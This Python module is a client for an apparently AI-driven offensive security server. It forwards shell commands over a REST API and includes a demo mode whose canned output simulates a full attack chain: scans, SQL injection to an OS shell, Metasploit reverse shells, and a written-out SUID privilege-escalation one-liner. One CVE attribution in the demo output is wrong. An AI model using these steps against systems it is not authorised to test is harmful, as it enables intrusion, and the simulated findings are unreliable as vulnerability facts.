"""HexStrike client — runs an approved command via the HexStrike REST API.

HexStrike-AI (hexstrike_server.py) exposes a REST endpoint, by default
    POST http://127.0.0.1:8888/api/command   body: {"command": "<shell command>"}
and returns JSON with the tool output. Different builds name the output field
differently, so we extract defensively.

In SIMULATE mode this returns canned output so the whole UI can be demoed with
no HexStrike server and no API key.
"""
import asyncio
import time

import httpx

from .config import HEXSTRIKE_URL, HEXSTRIKE_TIMEOUT, SIMULATE


def _extract_output(data) -> str:
    """Pull stdout-ish text out of whatever shape HexStrike returned."""
    if isinstance(data, str):
        return data
    if isinstance(data, dict):
        for key in ("stdout", "output", "result", "data", "message", "response"):
            val = data.get(key)
            if isinstance(val, str) and val.strip():
                out = val
                break
        else:
            out = str(data)
        stderr = data.get("stderr") or data.get("error")
        if isinstance(stderr, str) and stderr.strip():
            out = f"{out}\n[stderr] {stderr}"
        return out
    return str(data)


def _sim_output_for(command: str) -> str:
    """Return realistic canned tool output keyed off the command text, so the
    SIMULATE demo narrates a believable recon -> vuln -> exploit story instead
    of repeating the same nmap snippet for every tool."""
    c = command.lower()

    if "nmap" in c and "-sn" in c:
        return (
            "Starting Nmap 7.94 ( https://nmap.org )\n"
            "Nmap scan report for 10.10.14.1\nHost is up (0.0021s latency).\n"
            "Nmap scan report for 10.10.14.7\nHost is up (0.0033s latency).\n"
            "Nmap scan report for 10.10.14.12\nHost is up (0.0041s latency).\n"
            "Nmap done: 256 IP addresses (3 hosts up) scanned in 2.14 seconds"
        )
    if "nmap" in c and ("p80,443" in c.replace(" ", "") or "-p 80,443" in c):
        return (
            "Starting Nmap 7.94 ( https://nmap.org )\n"
            "Nmap scan report for the target (10.10.14.7)\n"
            "PORT    STATE SERVICE  VERSION\n"
            "80/tcp  open  http     Apache httpd 2.4.49 ((Unix))\n"
            "443/tcp open  ssl/http Apache httpd 2.4.49 ((Unix))\n"
            "Service Info: OS: Unix\n"
            "Nmap done: 1 IP address (1 host up) scanned in 4.82 seconds"
        )
    if "nmap" in c and "-p-" in c:
        return (
            "Starting Nmap 7.94 ( https://nmap.org )\n"
            "Nmap scan report for the target (10.10.14.7)\n"
            "PORT      STATE SERVICE      VERSION\n"
            "22/tcp    open  ssh          OpenSSH 7.2p2 Ubuntu\n"
            "80/tcp    open  http         Apache httpd 2.4.18\n"
            "139/tcp   open  netbios-ssn  Samba smbd 4.3.11\n"
            "445/tcp   open  microsoft-ds Samba smbd 4.3.11\n"
            "8080/tcp  open  http-proxy   nginx 1.14.0 (upload handler)\n"
            "Nmap done: 1 IP address (1 host up) scanned in 11.37 seconds"
        )
    if "nmap" in c:
        return (
            "Starting Nmap 7.94 ( https://nmap.org )\n"
            "Nmap scan report for the target (10.10.14.7)\n"
            "PORT     STATE SERVICE      VERSION\n"
            "22/tcp   open  ssh          OpenSSH 7.2p2 Ubuntu\n"
            "80/tcp   open  http         Apache httpd 2.4.18\n"
            "139/tcp  open  netbios-ssn  Samba smbd 4.3.11\n"
            "445/tcp  open  microsoft-ds Samba smbd 4.3.11\n"
            "3306/tcp open  mysql        MySQL 5.5.60\n"
            "Nmap done: 1 IP address (1 host up) scanned in 7.63 seconds"
        )

    if "gobuster" in c:
        return (
            "Gobuster v3.6\n===============================================\n"
            "/index.php            (Status: 200) [Size: 4523]\n"
            "/login.php            (Status: 200) [Size: 1980]\n"
            "/admin/               (Status: 301) [Size: 0]\n"
            "/uploads/             (Status: 200) [Size: 912]  <- directory listing enabled\n"
            "/api/                 (Status: 200) [Size: 213]\n"
            "/backup/              (Status: 301) [Size: 0]\n"
            "/.git/                (Status: 403) [Size: 277]\n"
            "===============================================\n"
            "Finished"
        )

    if "nuclei" in c:
        return (
            "[INF] Using Nuclei Engine 3.2.9 (templates: owasp/)\n"
            "[sql-injection:login] [http] [critical] http://target/login.php?user=1 "
            "[A03: Injection]\n"
            "[dir-listing] [http] [medium] http://target/uploads/ [A05: Security Misconfiguration]\n"
            "[outdated-apache] [http] [medium] http://target/ [A06: Vulnerable Components]\n"
            "[missing-auth-check] [http] [info] http://target/admin/ [A01: Broken Access Control]\n"
            "[INF] Scan completed in 6.4s: 4 findings (1 critical, 2 medium, 1 info)"
        )

    if "sqlmap" in c:
        return (
            "        ___\n       __H__\n sqlmap/1.8 — automatic SQL injection tool\n\n"
            "[INFO] testing connection to the target URL\n"
            "[INFO] GET parameter 'user' appears to be injectable\n"
            "[INFO] the back-end DBMS is MySQL >= 5.0.12\n"
            "web application technology: Apache 2.4.49\n"
            "back-end DBMS: MySQL >= 5.0.12\n"
            "[INFO] going to use a web backdoor for command execution\n"
            "[INFO] fetching file: '/tmp/tmpudfb.php'\n"
            "do you want to retrieve the command standard output? [Y/n] Y\n"
            "command standard output: 'www-data'\n"
            "os-shell> id\n"
            "command standard output: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'\n"
            "[INFO] command shell session 1 opened (http) on login.php"
        )

    if "enum4linux" in c:
        return (
            "Starting enum4linux v0.9.1\n"
            "[+] Got domain/workgroup name: WORKGROUP\n"
            "[+] Server allows session using username '', password ''\n"
            " Sharename       Type      Comment\n"
            " ---------       ----      -------\n"
            " print$          Disk      Printer Drivers\n"
            " tmp              Disk      All temporary files\n"
            " IPC$             IPC       IPC Service (samba 4.3.11)\n"
            "[+] Samba version: 4.3.11 — vulnerable to CVE-2017-7494 (usermap_script)"
        )

    if "msfconsole" in c and "usermap_script" in c:
        return (
            "[*] Started reverse TCP handler on 10.10.14.1:4444\n"
            "[*] Command shell session 1 opened (10.10.14.1:4444 -> target:139)\n"
            "whoami\n"
            "root\n"
            "id\n"
            "uid=0(root) gid=0(root) groups=0(root)\n"
            "root@target:~# "
        )
    if "msfconsole" in c:
        return (
            "[*] Started reverse TCP handler on 10.10.14.1:4444\n"
            "[*] Uploading payload via the vulnerable upload handler...\n"
            "[*] Command shell session 1 opened (10.10.14.1:4444 -> target:8080)\n"
            "id\n"
            "uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
            "www-data@target:/var/www/html$ "
        )

    if "linpeas" in c:
        return (
            "[+] Checking sudo rights...\n"
            "[+] Checking SUID files...\n"
            "-rwsr-xr-x 1 root root /usr/bin/python3.8   <- custom SUID bit, not stock!\n"
            "[+] python3.8 has SUID -> escalating:\n"
            "$ /usr/bin/python3.8 -c 'import os; os.setuid(0); os.system(\"/bin/bash -p\")'\n"
            "id\n"
            "uid=0(root) gid=0(root) groups=0(root)\n"
            "root@target:~# "
        )

    return (
        f"$ {command}\n"
        "[simulated] HexStrike executed the command.\n"
        "[simulated] (set SIMULATE=false in .env for real runs)"
    )


async def run_command(command: str) -> dict:
    """Execute one command via HexStrike. Returns {ok, output, meta}."""
    if SIMULATE:
        await asyncio.sleep(1.2)  # pretend a tool ran
        return {
            "ok": True,
            "output": f"$ {command}\n" + _sim_output_for(command),
            "meta": {"simulated": True, "duration_s": 1.2},
        }

    url = f"{HEXSTRIKE_URL}/api/command"
    started = time.perf_counter()
    try:
        async with httpx.AsyncClient(timeout=HEXSTRIKE_TIMEOUT) as client:
            resp = await client.post(url, json={"command": command, "use_cache": True})
            resp.raise_for_status()
            try:
                data = resp.json()
            except ValueError:
                data = resp.text
    except httpx.HTTPError as e:
        return {
            "ok": False,
            "output": f"[HexStrike error] could not reach {url}: {e}",
            "meta": {"error": str(e)},
        }

    return {
        "ok": True,
        "output": _extract_output(data),
        "meta": {"duration_s": round(time.perf_counter() - started, 2)},
    }


async def ping() -> bool:
    """Best-effort health check of the HexStrike server."""
    if SIMULATE:
        return True
    for path in ("/health", "/api/health", "/"):
        try:
            async with httpx.AsyncClient(timeout=5) as client:
                r = await client.get(f"{HEXSTRIKE_URL}{path}")
                if r.status_code < 500:
                    return True
        except httpx.HTTPError:
            continue
    return False
